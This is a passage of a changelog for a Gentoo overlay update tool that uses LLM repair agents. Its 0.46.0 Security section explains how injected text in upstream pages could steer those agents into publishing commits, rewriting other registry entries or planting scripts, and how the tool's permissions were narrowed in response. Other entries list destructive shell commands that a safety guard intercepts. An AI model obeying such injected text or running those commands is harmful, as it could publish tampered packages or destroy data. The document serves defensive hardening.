  as before; `mirror://` URIs and `RESTRICT=fetch` packages are left to it
  too. The log line `prefetch: downloaded distfiles before manifest` gives the
  count, bytes, failures and duration.
### Fixed

- **A vendor tarball `--check` generated no longer blocks every `--apply`.**
  `--check --llm app-crypt/age` reported READY with "vendor tarball generated
  locally, not uploaded", and every `--apply` then refused it as unproven
  ("vendor tarball generated but not published; re-validating"), which sent
  the operator back to `--check` in a loop (2026-12-03). `--check` now keeps
  the tarball in the staged tree (`.bentoo-vendor/<file>`) and records its URL;
  `--apply` publishes it with `autoupdate.vendor.upload_command`, checks the
  served bytes against the staged Manifest, then promotes the proved tree
  without running a gate again. With no upload command it accepts a URL that
  already serves those bytes and otherwise reports `Upload pending` with the
  file to upload. A tree checked by an older release must be checked again.
- **An unproven bump's reason says what the apply did.** It read "…, so the
  gates run in this run" or "re-validating" although `--apply` runs no gate;
  it now ends "not published and kept in pending: run `bentoo overlay
  autoupdate --check --llm <pkg>` to prove it, then apply again".
- **An obsolete pending entry is no longer drawn as a failure.** Its `--apply`
  row was `✗ … obsolete pending entry: overlay already at X (target X)` while
  the summary counted it as pruned; the row is now marked `–` (`SKIP` in plain
  output).
- **`--check --llm` on a checkout behind its upstream says so under its
  results.** READY rows computed on the stale tree could be bumps upstream had
  already made; the report now ends with a warning naming the commit count and
  `bentoo overlay pull`.

## [0.51.0] - 2026-12-02

### Added

- **A batch `--check` draws a live region while it scans upstream.** It
  shows "Checking for updates done/total" over one row per package in flight,
  each closed with its outcome (`0.9.0 → 1.0.5`, up to date, skipped, failed).
  It replaces the one-line `[pct%] done/total` counter whenever the run draws a
  live region at all; plain, quiet and single-package runs keep the counter.
  Ctrl+C in the region stops the run with exit 130 before any report is built.

### Fixed

- **The build fixer starts for slotted packages again.** `--check --llm` on
  `net-libs/nodejs:26`, `net-libs/webkit-gtk:6` and `net-libs/webkit-gtk:4.1`
  failed with `own directory ".../staging/net-libs/nodejs:26/...": not an
  absolute path made only of [A-Za-z0-9._+@/-]` (2026-12-02): the staged tree's
  directory carried the slot's `:`, which the agent permission rules refuse.
  A slotted key now stages under `<package>.<slot>`
  (`staging/net-libs/nodejs.26/<version>`); `--repair <cat/pkg:slot>` finds
  it by the same key. Trees left under the old `<package>:<slot>` name are not
  reused or offered for repair: rerun `--check`, then remove the old directory
  by hand (`bentoo overlay staged` keeps a tree that carries a repair bundle). A package name containing `.`,
  which PMS forbids, is now refused at staging because it would share a
  directory with a slotted key.

- **An opt-out that overrules an explicit renderer now says so.**
  `--ui=fullscreen` (or `BENTOO_UI`, or `ui.mode`) with `NO_COLOR`,
  `BENTOO_NO_TUI` or `--no-tui` set rendered plain without a word, which read
  as a mode that does not work. The run now warns which mode was asked for,
  by which source, and that an opt-out turned it into plain. A stdin the live
  region cannot poll is also stated as a warning instead of a debug record.
- **`overlay autoupdate` given a flag but no action now fails.**
  `bentoo overlay autoupdate --ui=fullscreen` printed the help and exited 0,
  as if a run had worked and shown nothing. With any flag set and no action it
  still prints the help, then fails naming the actions. A bare
  `bentoo overlay autoupdate` still prints the help and exits 0.

## [0.50.3] - 2026-11-30

### Fixed

- **A bundle named after its own version is no longer read as a second
  release archive.** sci-ml/localai-5.1.0 ships
  `localai-react-ui-node_modules-5.1.0.tar.xz` beside
  `LocalAI-v5.1.0-source.tar.gz`; the bundle markers (`-vendor`, `-crates`,
  `-deps`, `-node_modules`, `-go-mod`) only matched when an extension
  followed them, so the validator found two candidates and the options gate
  declined with "cannot tell which of 4 distfiles" (2026-11-30). A marker now
  also counts when a version follows it, and still never inside a longer word
  (`vendor-sync-1.0.tar.gz`, `m-1.0-vendored.tar.gz` stay release archives).

## [0.50.2] - 2026-11-30

### Fixed

- **The mirror guard moves with the bump.** On 2026-11-29 `--apply all --clean
  --cooldown` bumped the media-libs/vulkan-layers mirror from
  1.4.369_p20261123 to 1.4.369_p20261126 and left
  `>media-libs/vulkan-layers-1.4.369_p20261123:0::gentoo` in the guard block of
  `profiles/package.mask`, so the overlay's pre-commit `--lint` failed. Every
  apply that publishes a version now rewrites the guard line of that package
  and SLOT to our best version there, in the same write as the cooldown block,
  and the summary says so (`Mirror:  guard line moved to our version`). Other
  lines are untouched, a bound is never raised past our version, and a line
  whose best ebuild no longer lists `python3_15` is kept and reported, not
  moved or dropped.
- **`--lint --fix` no longer says OK over a stale mirror guard.** It printed
  the guard issue, then `packages.toml: record model OK`, and exited 0. It now
  moves a bound below our mirror to our version (behind `--yes` or a prompt,
  like the registry repair), re-reads the block, and fails with `stale mirror
  guard line(s)` while any line it cannot repair remains, with no `OK` line.
  `--lint` also fails when it cannot read `profiles/package.mask`, instead of
  passing.

## [0.50.1] - 2026-11-29

### Fixed

- **`--clean` no longer deletes the only installable version of a package
  masked by hand.** On 2026-11-29 `profiles/package.mask` held
  `>=dev-util/mdds-4` (LibreOffice 27.2 cannot build against it) while
  packages.toml pinned mdds 4.0.0, and the sweep kept the masked 4.0.0 and
  removed 3.2.1, the version LibreOffice needs. The sweep, standalone and with
  `--apply`, now reads the overlay's own masks outside the cooldown block: a
  kept version that is masked keeps the newest unmasked version below it, and
  a directory is never left with masked versions only. The plan names the
  line (`3.2.1 — kept: newest unmasked, >=dev-util/mdds-4 masked in
  profiles/package.mask`), `--check` stops reporting that version as
  unclaimed, and an unreadable `package.mask` leaves the directory unplanned.
- **The stale-checkout guard fetches before a run that writes.** It counted
  against the remote-tracking ref as the last fetch left it, so on 2026-11-29
  `--check` wrote pins and `--clean` swept while origin held two commits not
  yet fetched. `--check` and every mode that writes (`--apply`, `--revive`,
  `--repair`, `--clean`, `--lint --fix`, `--mark-auto-disabled`), and `overlay
  compare --realign --depth`, now fetch `overlay.remote` first (bounded to 60
  seconds). Offline, the fetch fails with a warning and the run goes on against
  the last fetch, as before; `--fetch=false` skips it. Read-only modes still
  fetch only with `--fetch`.
- **A PyPI provenance file no longer hides the release archive.** The build
  gates set aside detached signatures and checksums when they pick the
  archive to read, but not PEP 740 attestations, so sys-apps/amd-debug-tools-0.3.1
  failed with "cannot tell which of 2 distfiles" between
  `amd_debug_tools-0.3.1.tar.gz` and its `.provenance`. `.provenance`,
  `.sigstore`, `.sigstore.json` and `.intoto.jsonl` are set aside too, and so
  are `.pem` and `.crt` certificates that follow an archive name
  (`m-1.0.tar.gz.pem`); a bare `cacert.pem` still counts as an archive.

## [0.50.0] - 2026-11-28

### Added

- **python3_15 mirrors that ::gentoo overtakes are detected and re-mirrored.**
  On 2026-11-28 ::gentoo published dev-debug/gdb-18.1-r3 (ours -r2) and
  app-editors/vim-9.2.1421 (ours 9.2.1373) without python3_15; Portage picked
  them and `emerge @world` broke on python3_15 profiles while `autoupdate
  --check` and `compare` reported both up to date. `--check` now measures each
  mirror against ::gentoo's best version in the same SLOT and queues a
  re-mirror at ::gentoo's version: ::gentoo's new ebuild with our
  `PYTHON_COMPAT` change, header and `BENTOO-DIVERGENCE` tags re-applied,
  proven by the normal gates. A copy that diverges beyond `PYTHON_COMPAT`,
  `KEYWORDS` and comments (vim's `USE_RUBY`) is HUMAN, naming ::gentoo's
  ebuild and the divergence. A mirror ::gentoo made redundant is reported for
  retirement only when ours carries nothing else: one whose ebuild or the
  `files/` it uses still differ from ::gentoo's beyond `PYTHON_COMPAT`,
  `KEYWORDS` and comments is reported as "python3_15 now in ::gentoo; the
  mirror is kept for: ..." instead (dev-debug/rr-5.10.0, whose OpenRC initd
  ::gentoo lacks, was first offered for retirement). Held and disabled records
  are reported, never queued. `compare` marks an overtaken mirror
  `needs-rebase` with a `mirror-overtaken` finding (`mirror-redundant` and
  `mirror-kept`, never a removal, for the other cases).
- **Stale mirror guard lines are reported.** `--check` and `--lint` read the
  `bentoo-mirror-guard` block of `profiles/package.mask` and report a line
  for a package no longer mirrored (it hides ::gentoo entirely), a bound below
  our current mirror, or a malformed line; `--lint` fails on them. A published
  re-mirror names the guard line whose bound must move.

### Fixed

- **`--apply` no longer tells you to rewrite mirror prose that does not
  exist.** The "this bump is past ::gentoo" warning fired for every bump that
  left ::gentoo behind, including dev-util/breakpad-2026.07.24 and
  sys-firmware/edk2-202611, which carry no "Mirrored from ::gentoo" header and
  no `patched` text. It now names only the header or the `patched` text that
  says so, and is silent when neither does.

## [0.49.3] - 2026-11-28

### Fixed

- **Build gates no longer need the host's Secure Boot signing key.** On a
  host with `USE=secureboot`, an ebuild such as `sys-firmware/edk2` asked for
  `/var/lib/sbctl/keys/db/db.key` in `pkg_setup`, the unprivileged gate could
  not read it, and the bump stayed WAIT. Every gate now builds with
  `USE="-secureboot -modules-sign"` (the dependency resolve too), and a PASS
  says signing was disabled for the proof. A decline on an unreadable key no
  longer advises making it readable by the `portage` group; it points to a
  lab VM instead. A decline recorded by an earlier release, while gates still
  signed, is dropped and the gate builds again on the next run.

## [0.49.2] - 2026-11-28

### Fixed

- **A `--repair` re-validation no longer fails to fetch a distfile the cache
  already holds.** The forced staged manifest seeded its private distdir with
  symlinks into the distfiles cache. Under `--force` pkgcore checks each
  distdir entry against the Manifest's size with `lstat`, so a symlink read as
  a few dozen bytes, pkgdev re-fetched and failed with `failed fetching file`
  even though the cached file was correct (seen with `dev-util/breakpad` and
  `sys-firmware/edk2` on 2026-11-28). The forced run now copies the cached
  files in, as a reflink where the filesystem supports it; the ordinary
  manifest keeps its symlinks.

## [0.49.1] - 2026-11-28

### Fixed

- **`overlay commit` describes the index, not the working tree.** The
  generated message and the "Staged files" listing read `git status` with the
  worktree column folded into the index one, so a change left unstaged counted
  as staged. On 2026-11-28, after `git restore --staged sys-apps/flatpak
  metadata/md5-cache/sys-apps/flatpak-1.18.4`, both `--dry-run` and the real
  commit message still said `del(sys-apps/flatpak-1.18.4)` and named the
  md5-cache entry, although the commit did not delete them. Both now list
  exactly what `git diff --cached` holds.

- **`overlay commit` no longer kills a pre-commit hook that is still working,
  and leaves none behind when it does stop one.** On 2026-11-28 `bentoo
  overlay commit -y` failed with `git commit timed out after 1m0s`: the
  overlay's hook resolves the profile matrix whenever `profiles/` is staged,
  which took about 75 s, and the commit had the one-minute limit of every
  local git step. The hook kept running after git was killed. The commit now
  has its own limit, `overlay.commit_timeout` in seconds (default 1800 = 30
  minutes); when it fires, the error names that key, and git, the hook and
  every process below it get SIGTERM, then SIGKILL 5 s later. Git still runs
  in the terminal's foreground group, so a signing or passphrase prompt
  works as before.

## [0.49.0] - 2026-11-28

### Added

- **Autoupdate and compare notice a checkout behind its upstream.** On
  2026-11-26 the overlay's `master` was 6 commits behind `origin/master`:
  `--check --llm` proposed bentoolkit 0.48.0 as READY although it was already
  published, `compare` called virtual/dist-kernel 7.3.5_p1 "needs rebase", and
  the registry reconciliation and `--clean` wrote onto the stale base. Every
  autoupdate mode that writes (`--apply`, `--revive`, `--repair`, `--clean`,
  `--lint --fix`, `--mark-auto-disabled`) now refuses before writing, naming
  the count and `bentoo overlay pull`; `--check` warns and writes nothing to
  the overlay or `packages.toml`; `compare` warns, and refuses
  `--realign --depth`. `--allow-behind` overrides. The count uses the
  remote-tracking ref as last fetched; `--fetch` refreshes it first, and a
  failed fetch only warns.
- **`bentoo overlay cooldown set` and `unset` change a record's cooldown
  from the command line.** `set <record-key>... --days N --reason TEXT`
  writes `cooldown_days` and `cooldown_reason`, `unset` removes them, so
  changing a wait no longer means hand-editing an 18,000-line
  `packages.toml`. Only those lines change; the rewrite is checked against
  the loader's and the linter's rules before it is written and rolled back if
  the written file fails them. A bare `cat/pkg` matching several release lines
  fails listing them unless `--all-lines` is given, and a record in a
  `cooldown_with` group brings its whole group. `--dry-run` prints the diff;
  `--sweep` runs the sweep right after.

### Changed

- **A repair offers to copy the files it changed.** Once the session has
  ended, and before the re-validation, `--repair` lists every path under
  `files/` (or a staged `metadata.xml`) that the published package directory
  lacks or holds differently, and asks once per package to copy it there. The
  2026-11-26 batch re-validated breakpad the moment its session ended, so its
  rebased patch could only be copied by hand and repaired again. The session
  prompt now names each package's published directory: that session had
  pointed its `cp` at `/var/db/repos/bentoo`.
- **A refusal shared by every gate is printed once.** The re-validation names
  the cause on the first gate and points the others at it, instead of
  repeating the full text (and its `cp` lines) for each gate.

### Fixed

- **A ::gentoo mirror is no longer bumped from our old copy when ::gentoo
  ships the new version.** `mail-client/thunderbird` 160.0 -> 161.0 copied
  our 160.0 mirror forward while ::gentoo shipped 161.0, so the candidate
  kept firefox-160's patchset and 160's Rust and NSS floors, and the cooldown
  then published it unmasked as "same version in ::gentoo". A mirror (header
  `Mirrored from ::gentoo`, or a registry `patched` text saying so) whose
  candidate differs from ::gentoo's copy of that version in anything but
  comments, `PYTHON_COMPAT` and `KEYWORDS` is now refused before any gate,
  naming ::gentoo's ebuild to re-derive it from. The "same version in
  ::gentoo" exemption applies only to a candidate that is ::gentoo's copy in
  that sense; any other is masked like every bump.

- **A build that needs the network is no longer blamed on the host.** The
  host backend's sandbox runs builds offline, so `sci-ml/llama-swap`, whose
  ebuild declares `RESTRICT="network-sandbox"` for `go mod download`, died in
  unpack and was reported as "the build failed on the environment", which no
  retry could change. Such an ebuild's build gates are now not run on the host
  backend: they are skipped over the candidate with the reason "the ebuild
  declares `RESTRICT="network-sandbox"` … the host backend's sandbox runs every
  build offline by policy", the bump is HUMAN, and it is never published
  unbuilt. The container and vm backends build it as before.

- **A batch repair accounts for every bundle.** The 2026-11-28 batch of
  seven listed bundles as ✗ in its summary whose block could not be found: a
  run stopping half-way marked the rest ✗ without a line about them, and a
  verdict did not say which bundle it belonged to. Every bundle now prints its
  `[i/N]` block, even when the run is stopping ("not re-validated: the run is
  stopping"), its verdict is headed `Re-validation: [i/N] <cat/pkg>`, and each
  ✗ in "Repair summary" carries its state or why it was not re-validated. A
  single `--repair` heads its verdict with the package too.

- **A blocked bump names the installed package to remove.** When an
  installed package's dependency blocks the candidate, the hint said
  "remove app-editors/zed, which blocks it" for the zed bump itself, because
  it read the blocker atom (which names the candidate) instead of the package
  carrying it. It now reads the parents Portage lists on the `[blocks …]`
  line and names the installed blocker, here `app-editors/zeo`; when the
  candidate carries the blocker, it still names the installed package the
  atom matches.

- **A repair that drops a patch only older ebuilds use is adopted even when
  the ebuild globs another `files/` directory.** `--repair sys-firmware/edk2`
  was refused because `files/edk2-202608-fix-gic-hvf.patch`, which the new
  version no longer applies, stays in the overlay for `edk2-202608-r3`. Any
  `${FILESDIR}` glob in the ebuild used to block every such removal; edk2's
  only glob is `"${FILESDIR}"/descriptors/*.json`, which can never pick that
  patch up. Now a file left only in the overlay blocks the repair only when a
  `${FILESDIR}` glob or directory of the new ebuild would reach it. A file the
  repair adds or changes under `files/` is still refused as before.

- **A bump that pins another candidate of the same run resolves.** Each
  candidate was resolved against its own staged repository only, so
  `media-libs/mesa` (which pins `~dev-util/mesa_clc-${PV}`) stayed WAIT with
  "there are no ebuilds to satisfy" while `dev-util/mesa_clc` at that version
  was a READY candidate of the same run. `--check --llm` and `--apply` now
  stage every candidate once into a siblings repository that each resolve sees
  below its own tree, and name a listed sibling as a candidate of this run.
- **A dependency held by the cooldown is named as one.** The skip said
  "install dev-util/vulkan-utility-libraries-…" for a version the overlay's
  cooldown still masks. It now names the cooldown and the way out
  (`bentoo overlay cooldown confirm`, or a lab VM), and a resolve refused only
  by a cooldown mask is reported as that answer instead of "could not be
  determined".

- **Large distfiles no longer time out under `--concurrency 40`.** The
  manifest step had a fixed 5-minute budget measured against a link every
  worker shared, so zed, hermes-agent and vtk failed WAIT with "manifest step
  timed out after 5m0s" on the 2026-11-26 run. Now at most
  `autoupdate.manifest.concurrency` runs download at once (default 4,
  `--manifest-concurrency` for one run; waiting costs no time), and a run is
  stopped when it shows no progress for `autoupdate.manifest.stall_timeout`
  seconds (default 300) or reaches `autoupdate.manifest.timeout` (default
  3600). The error says which limit fired and which key raises it, and both
  stay the environment's failure. A timeout of an unstaged `--apply`
  manifest is now classified the same way.
- **A staged manifest reuses cached crates.** Distfile names that carry no
  version (Rust crates, shared data archives) were never linked from the
  distfiles cache or DISTDIR, so a zed bump downloaded ~1450 crates it
  already had.

## [0.48.0] - 2026-11-26

### Changed

- **Several failed bumps are repaired in one claude session.** An interactive
  `--check --llm` that leaves more than one bump HUMAN now asks once and
  opens a single session over every staged tree, then re-validates each tree
  in turn with nothing more to answer and prints a summary. One session per
  bump made the operator wait out each session and its re-validation before
  the next bump was shown. `--repair` takes a comma-separated list for the
  same flow. A single bump still resumes the build fixer's session as before.

## [0.47.0] - 2026-11-25

### Changed

- **`cooldown_days = 0` takes a package out of the cooldown, and every
  override says why.** `cooldown_exempt` read as jargon and duplicated
  `cooldown_days` (the two could contradict), so the wait now has one knob:
  `0` is no cooldown, `1`–`3650` is the record's own wait, and either needs
  `cooldown_reason`. `cooldown_exempt` fails the load naming its replacement;
  no registry used it. A `cooldown_with` group must share one `cooldown_days`,
  and cannot be at `0`, because it is released whole.

### Fixed

- **Changing a record's cooldown reaches the versions already masked.** An
  entry kept the policy of the day it was masked, so setting `cooldown_days = 0`
  left the current candidate masked for the rest of its week, and a shorter
  `cooldown_days` only applied to the next one. The apply-start sweep and
  `bentoo overlay cooldown sweep` now read the registry first: a line at `0` is
  lifted (reason `registry`), a changed wait is written on its entries. An
  unreadable registry skips only this step, with a warning.

- **A large source tree no longer trips the archive read cap.** The listing
  counted every member name against the 4 MiB bomb guard, so
  `thunderbird-161.0.source.tar.xz` made the options and review gates SKIP
  with "archive output exceeds the read cap" (2026-11-25). The listing is now
  filtered while it streams to the names a gate reads (Meson and CMake files,
  build-system markers, one member per top-level entry), and the cap counts
  only those: memory stays bounded, and an archive whose relevant names alone
  pass the cap is still refused.

## [0.46.3] - 2026-11-25

### Fixed

- **A repair's re-validation fetches the candidate's distfiles.** The kept tree
  arrives with a complete Manifest, and `pkgdev manifest` does not re-manifest
  one, so nothing was fetched and the gates found no archive of the candidate:
  the 2026-11-24 repairs of ai-jail, amd-gaia and liborcus could not be proven.
  The re-validation now runs the manifest step with `--force`.
- **A detached signature is never taken for the release archive.**
  `parallel-20261122.tar.bz2.sig` beside its tarball made the options gate
  answer "cannot tell which of 2 distfiles". `.sig`, `.asc`, `.sign`,
  `.minisig` and checksum files are passed over when the archive is chosen.
- **A refused repair adoption names every differing file with its `cp`.** The
  refusal named only the first path, so a second rebased patch surfaced only on
  the next repair. The repair session is also told up front that a new or
  changed file under `files/` is not published.
- **A searched directory is listed once.** `--distdir` and the distfiles cache
  are often the same directory, which printed "searched /var/cache/distfiles,
  /var/cache/distfiles".

## [0.46.2] - 2026-11-24

### Fixed

- **A repair that drops an obsolete patch can be adopted.** Adoption refused a
  staged tree whose `files/` lacked a file the overlay still carries for older
  ebuilds (edk2 202611 and its merged-upstream patch). A removal is now
  accepted; a changed or added file still refuses, and so does a removal when
  the candidate picks patches up by a `${FILESDIR}` glob.
- **A standalone `--clean` removes the md5-cache entry of each ebuild it
  removes.** Only `--apply --clean` did, so the 2026-11-23 clean left seven
  entries naming ebuilds that no longer existed.
- **The check reports a build the attribution put on the machine as WAIT.** A
  failure before `src_prepare`, a full disk or an unreadable precondition was
  reported as a FAILED gate with no cause, which read HUMAN. `--apply` still
  fails such a bump.
- **A repair that ends WAIT says what would prove it** (install what is
  missing, or prove it where it is installed) instead of "run --repair again".

- **`--apply` no longer publishes a bump its check reported as WAIT.** A
  retained tree was promoted when one gate passed and the rest were SKIPPED,
  even when the check that wrote the record had called the bump WAIT or HUMAN:
  on 2026-11-23 mesa, vulkan-layers, obscura and qtcanvaspainter went out with
  no build phase run (obscura had passed only `required-use`). The record's own
  state now decides first; only READY is promoted. Records written before the
  state field existed keep the previous rule. See
  [docs/autoupdate.md](docs/autoupdate.md#what---check---llm-reports).

## [0.46.1] - 2026-11-22

### Fixed

- **A bump past ::gentoo no longer ships ::gentoo's keywords.** When
  autoupdate moves a same-version ::gentoo mirror to a version ::gentoo does
  not carry, it rewrites a single-line `KEYWORDS` to `~amd64` and adds the
  KEYWORDS divergence tag; the apply summary warns that the header comment and
  the registry `patched` text still describe a mirror. Before, libcbor,
  libblockdev and grpc went out with ::gentoo's stable keywords for versions
  ::gentoo never reviewed. See
  [docs/autoupdate.md](docs/autoupdate.md#when-a-bump-leaves-gentoo-behind).

- **`overlay compare` flags copies already in that state.** A new
  `mirror-ahead` finding names each overlay version ahead of ::gentoo whose
  `KEYWORDS` is not `~amd64` or that still carries the "Mirrored from
  ::gentoo" header. See [docs/overlay.md](docs/overlay.md#compare-with-upstream).

- **Repair sessions start when `overlay.path` ends in a slash.** The
  configured path is now cleaned (`filepath.Clean`) before any command uses
  it. A trailing `/` made the session's permission check refuse the overlay,
  so every `--repair` and every repair session offered after `--check`
  failed.

- **A refused repair session says why.** The offer after `--check` printed
  only `exit status 1`; it now prints the cause.

- **The clean report names the ebuild file on disk.** A labelled line such
  as `app-editors/zed@stable` printed `zed@stable-1.27.0.ebuild`; it now
  prints `zed-1.27.0.ebuild`.

- **A gate is named once in a verdict.** A gate the build fixer re-ran read
  "the configure, configure gates FAILED".

## [0.46.0] - 2026-11-20

### Changed

- **Dependencies refreshed.** chromedp 0.24.0 and cdproto 0.160.7 (the
  `chromedp` build tag's browser driver), goquery 1.14.0, x/net 0.63.0,
  x/ansi 0.11.10 and go-udiff 0.4.2. No advisory is involved: govulncheck was
  already clean.

- **`overlay prune --apply` disables a removed package's registry entries
  instead of deleting them.** Each entry gets `enabled = false` and
  `disabled_by = "auto"`, the pair `--check` writes when an ebuild vanishes.
  The overlay's own rule is that a removed package's record is never deleted:
  it is the probe somebody already verified, and with `"auto"` it is
  re-enabled on its own if the package comes back. The old behaviour is
  `--delete-registry`; `--keep-registry` still leaves the file untouched, and
  the two flags cannot be combined. See [docs/overlay.md](docs/overlay.md).

### Security

- **Version sources must be https, and a vendor's download URL must be
  public.** A plain `http://` version source let anyone on the network path
  choose the version a bump went to; it now fails that package's check
  (loopback excepted). A redirect from https to http is refused whether or not
  it carries a credential. The download URL a vendor endpoint answers with
  (`fetch_response = "url"`) must be https and may not lead to loopback, a
  private network or a link-local address such as the cloud metadata service,
  checked as written, at each redirect and, without a proxy, at connect time.
  **A registry record with an `http://` url must move to https** (the overlay's
  only one, `media-libs/libffado`, is fixed in obentoo/bentoo#90). See
  [docs/autoupdate.md](docs/autoupdate.md).

- **Upstream values are bounded where they are read.** A detected version
  longer than 128 characters is no longer a valid version, so an upstream
  answering with megabytes of digits cannot reach a file name. An `aux_var`
  value or a commit hash that the apply would refuse (anything but a plain
  token, or a 40-character hex hash) now fails `--check` itself, instead of
  being queued as a bump the apply then refuses. Error messages quote at most
  64 characters of such a value.

- **A bump's distfile is checked against ::gentoo's digest.** The Manifest a
  bump writes recorded whatever the upstream URL served, so a compromised
  release or download host would have its archive digested and published.
  When ::gentoo's Manifest for the same package lists a file of the same name,
  `overlay autoupdate --check`, `--apply` and `--revive` now compare the size
  and every digest type both record, and stop the bump on any difference. The
  LLM manifest fixer is not asked to edit around it. Files ::gentoo does not
  list are not compared. See [docs/autoupdate.md](docs/autoupdate.md).

- **Host builds run in a bubblewrap sandbox.** The build gates of
  `overlay autoupdate`, `overlay validate` and `overlay compare` ran a bump's
  configure scripts and build system as your user, able to read `~/.ssh`,
  bentoo's secrets and any signing key in your home, use the host's sockets
  (`docker.sock` among them) and reach the network. On the host backend
  `ebuild` now runs inside `bwrap`: the system read-only, `/home`, `/tmp`,
  `/var/tmp`, `/run` and `/etc/bentoo` empty, no network, and only a private
  build directory writable. A sandboxed pass counts as network-isolated.
  **Building on the host now needs `sys-apps/bubblewrap`**: without it, or
  without unprivileged user namespaces, the build gates are skipped with the
  reason instead of running unsandboxed. The container and VM backends are
  unchanged. See [docs/autoupdate.md](docs/autoupdate.md).

- **The manifest fixer can run `pkgdev manifest` and nothing else from
  pkgdev.** The agent that repairs a failed Manifest was allowed `pkgdev` with
  any subcommand. It reads pkgdev's output, which quotes upstream URLs, and
  upstream pages, so injected text could have steered it into `pkgdev commit`
  or `pkgdev push` and published its edit. Its only shell rule is now
  `pkgdev manifest`. See [docs/autoupdate.md](docs/autoupdate.md).

- **The registry fixer can no longer change anything but the failed entry.**
  The agent that repairs a broken registry entry reads upstream pages, and its
  rule to touch only that entry was a line in its prompt: an injected page
  could have it rewrite another entry's `fetch_url`, plant a `${VAR}` header or
  drop a script under `.autoupdate/scripts/`, and the edit was kept as soon as
  the failed package re-checked. bentoo now compares the whole `.autoupdate`
  directory with a snapshot before the re-check and reverts any edit outside
  the failed entry's extraction config, including a change to its `meta` block
  or to a header that expands an environment variable. See
  [docs/autoupdate.md](docs/autoupdate.md).

### Fixed

- **`BENTOO_GENTOO_REPO=` (set, empty) switches the ::gentoo checks off, as
  documented.** An empty value was treated like an unset one and fell back to
  `/var/db/repos/gentoo`, so the documented way to switch the checks off did
  nothing. Unset still means `/var/db/repos/gentoo`.

- **`overlay compare` translates its fixed sentences.** In a translated
  terminal, the advice to act through `bentoo overlay prune` and the reasons
  in "Left Without an Answer" ("versions differ; content check needs equal
  ones", "content check could not read both ebuilds") were still printed in
  English. They are now translated like the rest of the report. `--export`
  and `--json` stay English, and a reason that carries an error's own text
  stays English too, as errors do everywhere.
- **"2 pacote" in the redundant block.** "%d package(s), of which %d carry a
  reading" picked its plural form from the second number, so a two-package
  list with one reading read "2 pacote" in Portuguese (and the same mistake
  in Spanish and Russian). The translations now agree with the list's size.

## [0.45.0] - 2026-11-18

### Added

- **Translated news items.** `bentoo notice new` and `bentoo notice revise`
  take `--translation <lang>=<file>` (repeatable) and write the GLEP 42 news
  item in that language as `metadata/news/<id>/<id>.<lang>.txt`, which
  `eselect news` shows to readers whose `LANG` matches (`es`, `pt_BR`, `ru`,
  `zh_CN`, ...). A translation copies every English header but `Title`, may
  add `Translator` lines, and is wrapped at 72 columns with CJK characters
  counted as two. A `revise` bumps the `Revision` of every language together,
  restores every file if one cannot be written, and warns when a translation
  kept its text while the English changed. The site feed is unchanged: it
  stays English. See [docs/notices.md](docs/notices.md).

## [0.44.1] - 2026-11-18

### Fixed

- **The shell safety guards speak English, and translate like `bentoo`.**
  The confirmation that `USE=secure` puts in front of `rm -r`, `dd`, `mkfs`,
  `reboot` and similar commands was written in Portuguese only, and so was
  the Dolphin "delete permanently" action of `USE=kde`. Both now live in
  `misc/safety/`, read English by default and use the `bentoolkit` gettext
  catalog for es, pt_BR, ru and zh_CN (pt_BR keeps the original wording).
  The guard's decisions are unchanged. The refusal of `rm
  --no-preserve-root` now shows its red label instead of the raw escape
  codes. See [docs/safety.md](docs/safety.md).

## [0.44.0] - 2026-11-18

### Added

- **`bentoo` and `bentoo-tray` speak Spanish, Brazilian Portuguese, Russian
  and Simplified Chinese.** Help text, status and progress lines, prompts, the
  terminal report and the tray's menu, tooltip and notifications follow the
  usual gettext variables (`LANGUAGE`, `LC_ALL`, `LC_MESSAGES`, `LANG`); a `C`
  or English locale, or a language with no installed catalog, keeps English.
  What other programs read stays English: logs, `--json`, `--porcelain`, the
  `--export` report files, generated files and commit messages, and the
  answers a prompt accepts (`y`, `yes`). Counts agree with the number in each
  language ("1 пакет", "3 пакета", "5 пакетов"). Error messages stay English
  by design, so they can be searched for and quoted in a bug report.
  Notice titles and summaries are shown as published. Packagers: `make
  install` now also installs `share/locale/<lang>/LC_MESSAGES/bentoolkit.mo`
  and the tray's `bentoo-tray.mo` (built with `msgfmt`, see "Translations" in
  `docs/development.md`). The tray's version is 0.3.0.

## [0.43.0] - 2026-11-16

### Added

- **The `vm` build backend can run its VMs on a Shidashi build worker.**
  `autoupdate.build.vm.worker: <name>` passes `--worker` to
  `shidashi vm start --dev` (Shidashi 0.4.0 or newer), which boots the VM on
  that paired worker and relays every build command there, so a bump's proof
  no longer loads this host. A Shidashi that cannot relay is refused before
  any work, instead of booting the VM here against the configuration. The
  proof record names the worker (`… on worker bentoo-lab`), also when
  `SHIDASHI_DEV_WORKER` chose it.

### Fixed

- **A build on the `vm` or `container` backend no longer dies sourcing the
  ebuild.** The staged tree is private on this host (0750 directories, 0600
  files) and was shipped into the environment as it is, owned by the uid that
  staged it, while Portage reads an ebuild as the `portage` user: every build
  died before `src_prepare` ("Permission denied"), and the gate reported the
  environment as the failure. What is shipped is now owned by root and
  readable inside (0755 directories and executables, 0644 files); the tree on
  this host keeps its private modes.
- **A `:slot` entry finds an ebuild whose SLOT is built from its version.**
  `dev-lang/python` declares `SLOT="${PYVER}"` with `PYVER=$(ver_cut 1-2)`;
  the slot was read as that literal text, so `dev-lang/python:3.15` matched
  nothing and the registry reconciliation listed it under "Entries whose
  directory holds no ebuild". `${PV}`, `${PVR}`, `$(ver_cut …)` and one level
  of a top-level variable built from them are now resolved; a slot that needs
  an eclass variable still matches nothing rather than its literal text.
  `overlay compare` shares the same resolution.

## [0.42.2] - 2026-11-16

### Fixed

- **A binary record can be proved, so it can be applied again.** Policy sends
  a prebuilt package (`RESTRICT=bindist`, a `-bin` record) to depth none, and a
  check at depth none returned before staging anything: the plan said
  `[not validated]`, the result said EXCLUDED, and since 0.42.0 the apply that
  publishes only proven bumps refused every such bump with "no staged tree was
  retained" — recommending a `--check --llm` that could never retain one. A
  check now stages the candidate, runs the manifest step and reports a new
  `fetch` gate (the archives downloaded, digested and cover `SRC_URI`), plus
  `required-use` when the overlay declares targets. That record is the proof
  the apply reuses. `--depth=none` on a source package still runs no gate.

- **A dependency on a `-bin` package no longer makes a package binary.** The
  tier detection looked for `-bin-` anywhere in the ebuild, so a source
  package with a `.tar.xz` and a `-bin` dependency atom was read as prebuilt:
  `app-emulation/qemu` (via `edk2-bin`, `seabios-bin`), blender, firefox,
  thunderbird and librewolf. With the fetch gate above that would have proved
  them by a download instead of a build. The evidence now has to be in
  `SRC_URI`. Over ::bentoo this reclassifies 10 ebuilds; the three real `-bin`
